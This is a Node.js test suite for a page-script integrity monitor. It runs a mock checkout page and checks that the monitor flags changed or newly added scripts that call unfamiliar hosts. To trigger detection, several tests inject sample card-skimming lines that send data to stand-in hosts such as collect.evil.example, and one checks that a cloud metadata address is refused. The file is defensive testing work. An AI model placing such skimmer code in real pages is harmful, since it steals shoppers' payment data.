'use strict';
const test = require('node:test');
const assert = require('node:assert');
const http = require('http');
const fs = require('fs');
const os = require('os');
const path = require('path');
const { execFileSync, spawnSync } = require('child_process');
const crypto = require('crypto');
const { snapshot, compare, exitCodeFor, sriMatches } = require('../src');
const { extractScripts } = require('../src/html');
const { hostsIn } = require('../src/hosts');

// A small shop whose files the tests change, the way an attacker would.
function shop() {
  const files = {
    '/checkout': () => `<!doctype html><html><head>
      <script src="/assets/app.js?v=1"></script>
      <script async src="${state.cdn}/vendor/reviews.js"></script>
      <script type="application/ld+json">{"@type":"Product"}</script>
      <!-- <script src="/old-commented-out.js"></script> -->
      <script>window.cart = {total: 42}; ${state.inline}</script>
      ${state.extraTag}
      </head><body>Pay</body></html>`,
    '/assets/app.js': () => state.app,
    '/vendor/reviews.js': () => state.reviews,
    '/evil.js': () => 'steal()',
  };
  const state = {
    app: 'console.log("app"); fetch("https://api.shop.example/cart")',
    reviews: 'document.write("stars")',
    inline: '',
    extraTag: '',
    down: false,
    cdn: '',
  };
  const server = http.createServer((req, res) => {
    const p = req.url.split('?')[0];
    if (state.down && p === '/checkout') { res.writeHead(503); return res.end(); }
    if (p === '/moved') { res.writeHead(302, { Location: '/checkout' }); return res.end(); }
    const f = files[p];
    if (!f) { res.writeHead(404); return res.end(); }
    res.writeHead(200, { 'Content-Type': p === '/checkout' ? 'text/html' : 'application/javascript' });
    res.end(f());
  });
  return new Promise(r => server.listen(0, '127.0.0.1', () => {
    const base = `http://127.0.0.1:${server.address().port}`;
    // The "CDN" is the same server under another name, so it is another host.
    state.cdn = `http://localhost:${server.address().port}`;
    r({ server, state, base, url: base + '/checkout' });
  }));
}

const P = { allowPrivate: true };
const levels = (f) => f.map(x => `${x.level}:${x.code}`);

test('extracts external, inline and preload scripts; skips JSON-LD and comments', () => {
  const r = extractScripts(`<script src=a.js></script><SCRIPT TYPE="module" SRC='b.js' integrity="sha384-x"></SCRIPT>
    <script type="application/ld+json">{}</script><!-- <script src=c.js></script> --><script>go()</script>
    <link rel="modulepreload" href="d.js"><link rel=preload as=script href=e.js><link rel=stylesheet href=f.css>`);
  assert.deepStrictEqual(r.external.map(e => e.src), ['a.js', 'b.js', 'd.js', 'e.js']);
  assert.strictEqual(r.external[1].integrity, 'sha384-x');
  assert.deepStrictEqual(r.inline.map(i => i.text), ['go()']);
});

test('a hostile page cannot make the scanner slow', () => {
  const t = Date.now();
  extractScripts('<script ' + 'a='.repeat(200000));
  extractScripts('<'.repeat(500000));
  hostsIn('"//' + 'a.'.repeat(300000));
  hostsIn('https://'.repeat(100000));
  assert.ok(Date.now() - t < 2000, `took ${Date.now() - t} ms`);
});

test('finds the hosts code names', () => {
  assert.deepStrictEqual([...hostsIn('fetch("https://collect.evil.example/x"); a="//cdn.shop.com/y"; b="file://x"; c="5 // comment"')].sort(), ['cdn.shop.com', 'collect.evil.example']);
});

test('integrity attribute is checked against the bytes', () => {
  const body = Buffer.from('x()');
  const good = 'sha384-' + crypto.createHash('sha384').update(body).digest('base64');
  assert.strictEqual(sriMatches(good, body), true);
  assert.strictEqual(sriMatches('sha384-AAAA', body), false);
  assert.strictEqual(sriMatches(null, body), null);
});

test('nothing changed: no findings, exit 0', async () => {
  const s = await shop();
  try {
    const lock = await snapshot([s.url], P);
    assert.strictEqual(lock.pages[s.url].scripts.length, 2);
    const f = compare(lock, await snapshot([s.url], P));
    assert.deepStrictEqual(f, []);
    assert.strictEqual(exitCodeFor(f), 0);
  } finally { s.server.close(); }
});

test('a trusted script changes and starts naming a new host: critical (OPTIMJACK, Convertr)', async () => {
  const s = await shop();
  try {
    const lock = await snapshot([s.url], P);
    s.state.reviews += ';new Image().src="https://collect.evil.example/c?d="+btoa(card)';
    const f = compare(lock, await snapshot([s.url], P));
    assert.deepStrictEqual(levels(f), ['critical:script_changed_names_new_host']);
    assert.deepStrictEqual(f[0].new_hosts, ['collect.evil.example']);
    assert.strictEqual(exitCodeFor(f), 1);
  } finally { s.server.close(); }
});

test('a script changes with no new host: high', async () => {
  const s = await shop();
  try {
    const lock = await snapshot([s.url], P);
    s.state.app += ';console.log(2)';
    assert.deepStrictEqual(levels(compare(lock, await snapshot([s.url], P))), ['high:script_changed']);
  } finally { s.server.close(); }
});

test('a cache-busting query on the same bytes is not a change', async () => {
  const s = await shop();
  try {
    const lock = await snapshot([s.url], P);
    const html = lock.pages[s.url];
    assert.ok(html.scripts.some(x => x.src.endsWith('?v=1')));
    // Same file under ?v=2: rewrite the lock as if the old copy was ?v=2.
    for (const x of html.scripts) x.src = x.src.replace('?v=1', '?v=2');
    assert.deepStrictEqual(compare(lock, await snapshot([s.url], P)), []);
  } finally { s.server.close(); }
});

test('a new script tag from a new host: critical; from a known host: high', async () => {
  const s = await shop();
  try {
    const lock = await snapshot([s.url], P);
    s.state.extraTag = '<script src="https://evil.example/x.js"></script>';
    const evil = { ...P, fetchImpl: async (u, o) => (u.startsWith('https://evil.example/') ? new Response('steal()', { status: 200 }) : fetch(u, o)) };
    let f = compare(lock, await snapshot([s.url], evil));
    assert.ok(f.some(x => x.level === 'critical' && x.code === 'script_added_new_host'), levels(f).join());
    s.state.extraTag = '<script src="/evil.js"></script>';
    f = compare(lock, await snapshot([s.url], P));
    assert.deepStrictEqual(levels(f), ['high:script_added']);
  } finally { s.server.close(); }
});

test('code written into the page that names a new host: critical', async () => {
  const s = await shop();
  try {
    const lock = await snapshot([s.url], P);
    s.state.inline = 'var s=document.createElement("script");s.src="https://cdn-jquery.example/x.js";document.head.appendChild(s)';
    const f = compare(lock, await snapshot([s.url], P));
    assert.deepStrictEqual(levels(f), ['critical:inline_names_new_host', 'info:inline_changed']);
  } finally { s.server.close(); }
});

test('an inline change that names no new host is only a note', async () => {
  const s = await shop();
  try {
    const lock = await snapshot([s.url], P);
    s.state.inline = 'window.csrf="abc123"';
    const f = compare(lock, await snapshot([s.url], P));
    assert.deepStrictEqual(levels(f), ['info:inline_changed']);
    assert.strictEqual(exitCodeFor(f), 0);
  } finally { s.server.close(); }
});

test('a page that cannot be read is reported, never passed as clean', async () => {
  const s = await shop();
  try {
    const lock = await snapshot([s.url], P);
    s.state.down = true;
    const f = compare(lock, await snapshot([s.url], P));
    assert.deepStrictEqual(levels(f), ['high:page_not_checked']);
    assert.strictEqual(exitCodeFor(f), 3, 'could not check is exit 3, not a finding');
  } finally { s.server.close(); }
});

test('redirects are followed', async () => {
  const s = await shop();
  try {
    const snap = await snapshot([s.base + '/moved'], P);
    assert.strictEqual(snap.pages[s.base + '/moved'].scripts.length, 2);
  } finally { s.server.close(); }
});

test('the command line: init, check, change, check fails, accept, check passes', async () => {
  const s = await shop();
  const dir = fs.mkdtempSync(path.join(os.tmpdir(), 'sw-'));
  const bin = path.join(__dirname, '..', 'bin', 'scriptwatch.js');
  const run = (...a) => new Promise(r => {
    const { execFile } = require('child_process');
    execFile(process.execPath, [bin, ...a], { cwd: dir }, (err, stdout, stderr) => r({ code: err ? err.code : 0, out: stdout + stderr }));
  });
  try {
    assert.strictEqual((await run('init', s.url, '--allow-private')).code, 0);
    assert.strictEqual((await run('init', s.url, '--allow-private')).code, 2, 'refuses to overwrite');
    assert.strictEqual((await run('check')).code, 0);
    s.state.reviews += ';fetch("https://collect.evil.example")';
    const bad = await run('check');
    assert.strictEqual(bad.code, 1);
    assert.match(bad.out, /CRITICAL/);
    assert.match(bad.out, /collect\.evil\.example/);
    assert.strictEqual((await run('check')).code, 1, 'stays red until accepted');
    const noYes = await run('accept', '--reason', 'test');
    assert.strictEqual(noYes.code, 2, 'accepted a CRITICAL change without --yes');
    assert.match(noYes.out, /CRITICAL/);
    const noWhy = await run('accept', '--yes');
    assert.strictEqual(noWhy.code, 2, 'accepted with no reason');
    assert.match(noWhy.out, /needs a reason/);
    assert.strictEqual((await run('accept', '--yes', '--reason', 'our own test change')).code, 0);
    assert.strictEqual((await run('check')).code, 0);
    const j = JSON.parse((await run('check', '--json')).out);
    assert.deepStrictEqual(j.findings, []);
  } finally { s.server.close(); }
});

test('private addresses are refused unless asked for', async () => {
  const s = await shop();
  try {
    const snap = await snapshot([s.url]);
    assert.strictEqual(snap.pages[s.url].error, 'private_address');
    const meta = await snapshot(['http://169.254.169.254/latest/meta-data/']);
    assert.strictEqual(Object.values(meta.pages)[0].error, 'private_address');
    const mapped = await snapshot(['http://[::ffff:127.0.0.1]:1/']);
    assert.strictEqual(Object.values(mapped.pages)[0].error, 'private_address');
    // A public address is never refused (Node matched every IPv4 address against a ::ffff:0:0/96 rule).
    const { fetchText } = require('../src/fetch');
    const pub = await fetchText('http://93.184.215.14/', { fetchImpl: async () => new Response('ok', { status: 200 }) });
    assert.strictEqual(pub.ok, true, JSON.stringify(pub));
  } finally { s.server.close(); }
});

test('a token swap is HIGH (a selector or payload swap looks the same); --volatile makes it a note', async () => {
  const s = await shop();
  try {
    s.state.app = 'q("input[name=newsletter_signup_email]")';
    const lock = await snapshot([s.url], P);
    s.state.app = 'q("input[name=checkout_card_number_field]")';
    assert.deepStrictEqual(levels(compare(lock, await snapshot([s.url], P))), ['high:script_changed']);
    lock.volatile = [s.base + '/assets/app.js'];
    assert.deepStrictEqual(levels(compare(lock, await snapshot([s.url], P))), ['info:volatile_script_changed']);
  } finally { s.server.close(); }
});

test('session ids in a script URL are not part of its name; a container id is', () => {
  const { scriptKey } = require('../src');
  assert.strictEqual(scriptKey('https://st.dy.com/st?sec=8786363&jsession=zzhbsswvbs1176ai1n6rk31j3oblxr45'), scriptKey('https://st.dy.com/st?sec=8786363&jsession=t45r2xck7d5jbt2a5pebhuoi633e5yus'));
  assert.notStrictEqual(scriptKey('https://www.googletagmanager.com/gtag/js?id=G-LEGIT123'), scriptKey('https://www.googletagmanager.com/gtag/js?id=G-EVIL4567'));
  assert.notStrictEqual(scriptKey('https://www.googletagmanager.com/gtm.js?id=GTM-ABC123'), scriptKey('https://www.googletagmanager.com/gtm.js?id=GTM-XYZ789'));
});

test('a vendor naming its own subdomain is not a new host; another company is', async () => {
  const { siteOf } = require('../src');
  assert.strictEqual(siteOf('b.clarity.ms'), 'clarity.ms');
  assert.strictEqual(siteOf('cdn.shop.co.uk'), 'shop.co.uk');
  const s = await shop();
  try {
    s.state.app = 'fetch("https://api.shop.example/cart")';
    const lock = await snapshot([s.url], P);
    s.state.app = 'fetch("https://api.shop.example/cart");fetch("https://eu.api.shop.example/x")';
    assert.deepStrictEqual(levels(compare(lock, await snapshot([s.url], P))), ['high:script_changed']);
    s.state.app = 'fetch("https://api.shop.example/cart");fetch("https://shop-example-cdn.com/x")';
    assert.deepStrictEqual(levels(compare(lock, await snapshot([s.url], P))), ['critical:script_changed_names_new_host']);
  } finally { s.server.close(); }
});

test('--version and -v print the package version', () => {
  const { spawnSync } = require('child_process');
  const v = require('../package.json').version;
  for (const a of [['--version'], ['-v'], ['version']]) {
    const r = spawnSync(process.execPath, [require('path').join(__dirname, '..', 'bin', 'scriptwatch.js'), ...a], { encoding: 'utf8' });
    assert.strictEqual(r.status, 0);
    assert.strictEqual(r.stdout.trim(), v, a.join(' '));
  }
});
